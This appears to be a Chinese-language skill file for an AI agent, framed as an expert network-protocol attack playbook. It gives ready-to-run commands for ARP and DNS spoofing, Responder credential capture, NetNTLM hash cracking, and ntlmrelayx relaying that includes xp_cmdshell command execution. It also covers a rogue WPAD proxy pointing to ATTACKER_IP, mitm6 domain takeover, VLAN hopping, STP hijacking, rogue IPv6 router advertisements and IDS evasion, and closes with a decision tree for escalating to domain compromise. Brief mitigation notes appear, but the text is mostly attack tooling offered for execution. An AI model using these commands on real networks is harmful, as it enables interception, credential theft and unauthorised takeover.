---
name: network-protocol-attacks
description: >-
  网络协议攻击——利用 ARP 欺骗等二/三层协议时用。
category: system
layer: technique
tags: [technique, system, network, protocol]
---

# 技能：网络协议攻击——专家攻击剧本

> **加载判据**：专家级网络协议攻击技术。

## 1. ARP 欺骗

### 免费 ARP——MitM 定位

```bash
# arpspoof（dsniff 套件）
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i eth0 -t VICTIM_IP GATEWAY_IP &
arpspoof -i eth0 -t GATEWAY_IP VICTIM_IP &

# ettercap——带嗅探的 ARP 投毒
ettercap -T -q -i eth0 -M arp:remote /VICTIM_IP// /GATEWAY_IP//

# bettercap——现代框架
bettercap -iface eth0
> set arp.spoof.targets VICTIM_IP
> arp.spoof on
> net.sniff on
```

### 选择性目标定位

```bash
# bettercap——针对特定主机，避免被检测
> set arp.spoof.targets 10.0.0.50,10.0.0.51
> set arp.spoof.fullduplex true
> set arp.spoof.internal true
> arp.spoof on
```

### 检测指标

- ARP 表中出现重复的 MAC 地址
- 来自非网关 IP 的免费 ARP 风暴
- 工具：`arpwatch`、静态 ARP 条目、802.1X 端口认证
## 2. LLMNR / NBT-NS / mDNS 投毒

### Responder——凭据捕获

```bash
# 基础投毒（LLMNR + NBT-NS + mDNS）
responder -I eth0 -dwPv

# 关键标志：
# -d  为 DHCP 广播请求启用应答（指纹识别）
# -w  启动 WPAD 流氓代理
# -P  对 WPAD 强制 NTLM 认证
# -v  详细输出

# 仅分析模式（被动，不投毒）
responder -I eth0 -A
```

### 捕获的哈希格式

| 协议 | 哈希类型 | Hashcat 模式 | 可破解性 |
|---|---|---|---|
| NTLMv1 | NetNTLMv1 | 5500 | 快速——彩虹表可行 |
| NTLMv2 | NetNTLMv2 | 5600 | 中等——字典 + 规则 |
| NTLMv1-ESS | NetNTLMv1 | 5500 | 快速——与 NTLMv1 相同 |

```bash
# 破解捕获的哈希
hashcat -m 5600 hashes.txt wordlist.txt -r rules/best64.rule
john --format=netntlmv2 hashes.txt --wordlist=wordlist.txt
```

### 用中继代替破解

```bash
# ntlmrelayx——将捕获的 NTLM 中继到其他服务
ntlmrelayx.py -tf targets.txt -smb2support
ntlmrelayx.py -t ldaps://DC01 --delegate-access    # RBCD 攻击
ntlmrelayx.py -t mssql://DB01 -q "exec xp_cmdshell 'whoami'"
```## 3. WPAD 滥用

```bash
# 带 WPAD 代理的 Responder
responder -I eth0 -wPv

# WPAD 流程：
# 1. 客户端向 DHCP 查询 WPAD → 向 DNS 查询 wpad.domain.com → LLMNR/NBT-NS
# 2. Responder 以流氓 wpad.dat 应答
# 3. 浏览器使用攻击者的代理 → 强制 NTLM 认证 → 凭据捕获
```

### 手工构造 WPAD PAC 文件

```javascript
// 流氓 wpad.dat 内容
function FindProxyForURL(url, host) {
    return "PROXY ATTACKER_IP:3128; DIRECT";
}
```## 4. DHCPv6 攻击——mitm6

即使在仅 IPv4 的网络中，Windows 客户端默认也会发送 DHCPv6 请求。

```bash
# mitm6 → DNS 接管 → NTLM 中继
mitm6 -d domain.com

# 并行：将捕获的 NTLM 中继到 LDAP(S) 以实现委派
ntlmrelayx.py -6 -t ldaps://DC01 -wh fakewpad.domain.com -l loot --delegate-access

# 攻击链：
# 1. mitm6 应答 DHCPv6 → 将攻击者设为 IPv6 DNS
# 2. 受害者的 DNS 查询流向攻击者 → WPAD 重定向
# 3. 强制 NTLM 认证 → 中继到 LDAP → 创建机器账户或 RBCD
```

### 关键条件

- 目标上禁用 SMB 签名（用于 SMB 中继）
- DC 上未强制 LDAP 签名（用于 LDAP 中继）
- Domain Computers 配额 > 0（用于创建机器账户，默认：10）
## 5. VLAN 跳跃

### 交换机欺骗（DTP）

```bash
# yersinia——通过 DTP 攻击协商 trunk
yersinia dtp -attack 1 -interface eth0

# frogger.sh——通过 DTP 自动 VLAN 跳跃
./frogger.sh
# 发送 DTP 帧 → 交换机启用 trunk → 可访问所有 VLAN

# trunk 建立后：
modprobe 8021q
vconfig add eth0 TARGET_VLAN
ifconfig eth0.TARGET_VLAN 10.10.10.1 netmask 255.255.255.0 up
```

### 双重标记（802.1Q）

```bash
# 构造双重标记帧：外层 = 原生 VLAN，内层 = 目标 VLAN
# scapy：
from scapy.all import *
pkt = Ether()/Dot1Q(vlan=1)/Dot1Q(vlan=100)/IP(dst="TARGET")/ICMP()
sendp(pkt, iface="eth0")

# 局限：仅单向（响应流向真实网关）
# 对盲攻击有效（例如针对服务器）
```

### 缓解

- 禁用 DTP：`switchport nonegotiate`
- 将原生 VLAN 设为未使用：`switchport trunk native vlan 999`
- 裁剪 VLAN：trunk 端口只允许必要的 VLAN
## 6. STP 操纵

### 根网桥抢占

```bash
# yersinia——以最低优先级抢占根网桥
yersinia stp -attack 4 -interface eth0

# 发送优先级为 0 的 BPDU → 成为根网桥
# 所有流量流经攻击者 → MitM
```

### 拓扑变更攻击

```bash
# 发送 TC（拓扑变更）BPDU → 强制刷新 MAC 表
yersinia stp -attack 1 -interface eth0
# 交换机临时向所有端口泛洪 → 嗅探流量
```

### 缓解

- 在接入端口启用 BPDU Guard
- 在指定端口启用 Root Guard
- `spanning-tree portfast bpduguard enable`
## 7. DNS 欺骗

### DNS 缓存投毒

```bash
# bettercap DNS 欺骗
bettercap -iface eth0
> set dns.spoof.domains target.com, *.target.com
> set dns.spoof.address ATTACKER_IP
> dns.spoof on

# ettercap DNS 欺骗（通过 etter.dns 配置）
echo "target.com A ATTACKER_IP" >> /etc/ettercap/etter.dns
ettercap -T -q -i eth0 -P dns_spoof -M arp:remote /VICTIM// /GATEWAY//
```

### Kaminsky 攻击变体

用伪造的响应对递归解析器发起泛洪，针对随机子域名，每个响应都包含一个恶意权威记录段，将 NS 记录指向攻击者控制的服务器。
## 8. IPv6 攻击

### 路由通告欺骗

```bash
# 发送流氓 RA → 受害者将攻击者配置为默认网关
atk6-fake_router6 eth0 ATTACKER_IPV6_PREFIX/64

# THC-IPv6 套件，用于全面的 IPv6 攻击
atk6-parasite6 eth0     # ICMPv6 邻居欺骗
atk6-redir6 eth0 ...    # 通过 ICMPv6 重定向实现流量重定向
```

### SLAAC 滥用

```bash
# 通告流氓前缀 → 受害者自动配置 IPv6 地址
# 结合流氓 DNS（RA 选项）→ 在 IPv6 上实现完整 MitM
# Windows 默认优先使用 IPv6 而非 IPv4
```## 9. IDS/IPS 规避

| 技术 | 方法 | 工具/标志 |
|---|---|---|
| IP 分片 | 将 payload 拆分到多个分片中 | `nmap -f`, `fragroute` |
| TTL 操纵 | 设置 TTL 使其在 IDS 处过期但能到达目标 | `fragroute` |
| 编码规避 | URL/Unicode/hex 编码 | 手工、自定义脚本 |
| 会话拼接 | 将 TCP payload 拆分到多个段中 | `fragroute`, `nmap --data-length` |
| 基于时间 | 慢速扫描以规避基于速率的检测 | `nmap -T0`, `nmap -T1` |
| 诱饵扫描 | 将真实扫描与诱饵源 IP 混合 | `nmap -D RND:10` |
| 空闲/僵尸扫描 | 使用空闲主机作为扫描代理 | `nmap -sI ZOMBIE_IP` |

```bash
# fragroute——分片并重新排序数据包
echo "ip_frag 8" > /tmp/frag.conf
echo "order random" >> /tmp/frag.conf
fragroute -f /tmp/frag.conf TARGET_IP

# nmap 规避组合
nmap -sS -f --mtu 24 --data-length 50 -D RND:5 -T2 TARGET   # 规避技巧知识（RAPIER 执行时用 job_start(command=...)）
```## 10. 决策树

```
已获得网络访问权限——想通过网络攻击扩大战果
│
├── 与目标位于同一广播域？
│   ├── 是 → ARP 欺骗实现 MitM (§1)
│   │   └── 捕获明文凭据或重定向流量
│   └── 否 → 需要先 VLAN 跳跃 (§5)
│       ├── DTP 启用？→ 交换机欺骗
│       └── 知道原生 VLAN？→ 双重标记
│
├── Windows 环境？
│   ├── LLMNR/NBT-NS 启用？（默认是）
│   │   └── 运行 Responder (§2) → 捕获 NetNTLM 哈希
│   │       ├── NTLMv1？→ 快速破解或中继
│   │       └── NTLMv2？→ 中继 (§2) 或用规则破解
│   │
│   ├── 配置了 WPAD 或自动检测？→ WPAD 滥用 (§3)
│   │
│   └── IPv6 未加固？（默认）→ mitm6 + ntlmrelayx (§4)
│       └── LDAP 中继 → RBCD → 攻陷域
│
├── 需要 DNS 控制？
│   ├── 已建立 MitM？→ DNS 欺骗 (§7)
│   └── DHCPv6 可用？→ 用 mitm6 接管 DNS (§4)
│
├── 交换机管理配置薄弱？
│   ├── BPDU Guard 关闭？→ STP 根网桥抢占 (§6)
│   └── DTP 启用？→ VLAN 跳跃 (§5)
│
├── IPv6 攻击面？
│   └── RA 欺骗 / SLAAC 滥用 (§8) → 在 IPv6 上实现 MitM
│
└── 路径中存在 IDS/IPS？
    └── 应用规避技术 (§9)——分片、时间、编码
```